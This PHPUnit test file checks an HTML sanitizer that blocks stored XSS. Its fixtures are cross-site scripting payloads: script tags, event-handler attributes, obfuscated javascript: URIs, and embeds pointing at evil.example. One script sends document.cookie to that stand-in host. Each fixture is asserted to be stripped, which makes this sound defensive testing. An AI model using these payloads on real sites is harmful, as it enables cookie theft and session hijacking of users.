<?php

declare(strict_types=1);

namespace Tests\Unit\Modules\Content;

use Modules\Content\Domain\SanitizedHtml;
use PHPUnit\Framework\TestCase;

/**
 * D05-BUILD-01 (CNT-001): the strict-whitelist sanitizer — the
 * stored-XSS line of defense. Every fixture here is an ATTACK the
 * sanitizer must defeat; the allowed-markup fixtures prove the
 * whitelist does not over-strip (an allowlist that strips everything
 * would "pass" every denial while breaking the product).
 *
 * @covers CNT-001
 */
final class SanitizedHtmlTest extends TestCase
{
    /** @return list<list{string, string}> */
    public static function attackProvider(): array
    {
        return [
            // <script> removed WITH its content — never its text.
            ['<script>alert(1)</script>', ''],
            ['<p>a</p><script>alert(1)</script><p>b</p>', '<p>a</p><p>b</p>'],
            // Attribute-borne: on* handlers never survive (the attribute
            // drops; the safe element itself stays — the anchor keeps its
            // good href, the forced rel rides along).
            ['<img src=x onerror=alert(1)>', ''],
            ['<p onclick="alert(1)">text</p>', '<p>text</p>'],
            ['<a href="https://x.example" onclick="alert(1)">x</a>', '<a href="https://x.example" rel="noopener nofollow">x</a>'],
            // javascript: scheme: the whole anchor drops to its text.
            ['<a href="javascript:alert(1)">bad</a>', 'bad'],
            ['<a href="JaVaScRiPt:alert(1)">bad</a>', 'bad'],
            ['<a href=" javascript:alert(1)">bad</a>', 'bad'],
            ['<a href="j&#97;vascript:alert(1)">bad</a>', 'bad'],
            ['<a href="data:text/html;base64,PHNjcmlwdD4=">bad</a>', 'bad'],
            ['<a href="vbscript:msgbox(1)">bad</a>', 'bad'],
            // The orphan-closing-anchor case (an earlier sanitizer draft
            // let it through: the javascript: opener was dropped but its
            // orphan </a> closed the NEXT good anchor's tag).
            ['<a href="javascript:alert(1)">bad</a><a href="https://x.example">good</a>', 'bad<a href="https://x.example" rel="noopener nofollow">good</a>'],
            // Dangerous embeds removed entirely (img/svg/iframe/object/
            // embed — the embed allowlist is DEC-021's own question).
            ['<svg onload=alert(1)><circle/></svg><p>after</p>', '<p>after</p>'],
            ['<iframe src="https://evil.example"></iframe><p>after</p>', '<p>after</p>'],
            ['<object data="https://evil.example/x.swf"></object>after', 'after'],
            ['<embed src="https://evil.example/x.svg">', ''],
            ['<img src="https://evil.example/x.png" alt="a">a', 'a'],
            ['<style>p{background:url(javascript:alert(1))}</style><p>after</p>', '<p>after</p>'],
            // Comment-borne payloads never survive either.
            ['<!-- <script>alert(1)</script> --><p>a</p>', '<p>a</p>'],
            ['<!--[if IE]><script>alert(1)</script><![endif]--><p>a</p>', '<p>a</p>'],
            // head-ish elements removed with content.
            ['<form action="https://evil.example"><input name="x"></form>after', 'after'],
            ['<textarea>lorem</textarea>after', 'after'],
            // Unknown-but-harmless element: tags strip, text stays.
            ['<span>lorem</span>', 'lorem'],
            ['<div>lorem</div>', 'lorem'],
            ['<table><tr><td>lorem</td></tr></table>', 'lorem'],
            // class/id/style are never attributes on the whitelist.
            ['<p class="x" id="y" style="color:red">t</p>', '<p>t</p>'],
        ];
    }

    /**
     * @dataProvider attackProvider
     */
    public function testAttacksAreDefeated(string $attack, string $expected): void
    {
        $this->assertSame($expected, SanitizedHtml::sanitize($attack));
    }

    /** @return list<list{string, string}> */
    public static function allowedMarkupProvider(): array
    {
        return [
            ['<p>hello</p>', '<p>hello</p>'],
            ['<strong>bold</strong>', '<strong>bold</strong>'],
            ['<em>it</em><u>u</u><s>s</s>', '<em>it</em><u>u</u><s>s</s>'],
            ['<h2>Two</h2><h3>Three</h3><h4>Four</h4>', '<h2>Two</h2><h3>Three</h3><h4>Four</h4>'],
            ['<ul><li>one</li><li>two</li></ul>', '<ul><li>one</li><li>two</li></ul>'],
            ['<ol><li>a</li></ol>', '<ol><li>a</li></ol>'],
            ['<blockquote>q</blockquote>', '<blockquote>q</blockquote>'],
            ['<pre><code>x()</code></pre>', '<pre><code>x()</code></pre>'],
            ['line<br>break', 'line<br>break'],
            // Good anchors keep href and gain the forced rel.
            ['<a href="https://x.example">x</a>', '<a href="https://x.example" rel="noopener nofollow">x</a>'],
            ['<a href="http://x.example">x</a>', '<a href="http://x.example" rel="noopener nofollow">x</a>'],
            ['<a href="mailto:a@x.example">m</a>', '<a href="mailto:a@x.example" rel="noopener nofollow">m</a>'],
            // A pre-existing rel is overridden (forced, not merged).
            ['<a href="https://x.example" rel="friend">x</a>', '<a href="https://x.example" rel="noopener nofollow">x</a>'],
        ];
    }

    /**
     * @dataProvider allowedMarkupProvider
     */
    public function testAllowedMarkupSurvives(string $markup, string $expected): void
    {
        $this->assertSame($expected, SanitizedHtml::sanitize($markup));
    }

    /** Text-level escaping: raw angle brackets never survive as markup. */
    public function testRawTextIsEntityEscaped(): void
    {
        $this->assertSame('a &lt; b', SanitizedHtml::sanitize('a < b'));
        // An allowed OPEN tag is a real tag (the allowlist cannot know the
        // author meant it literally) — the output stays safe markup.
        $this->assertSame('<p> not markup', SanitizedHtml::sanitize('<p> not markup'));
    }

    /** Mixed document: attack + allowed + unknown all in one pass. */
    public function testAMixedDocumentIsSanitizedAsAWhole(): void
    {
        $attack = '<h2>Title</h2>'
            . '<script>fetch("https://evil.example?c="+document.cookie)</script>'
            . '<p>Read <a href="https://fontmarket.example">more</a> <span>now</span>'
            . '<a href="javascript:alert(1)">sneaky</a></p>';

        $this->assertSame(
            '<h2>Title</h2><p>Read <a href="https://fontmarket.example" rel="noopener nofollow">more</a> nowsneaky</p>',
            SanitizedHtml::sanitize($attack),
        );
    }
}
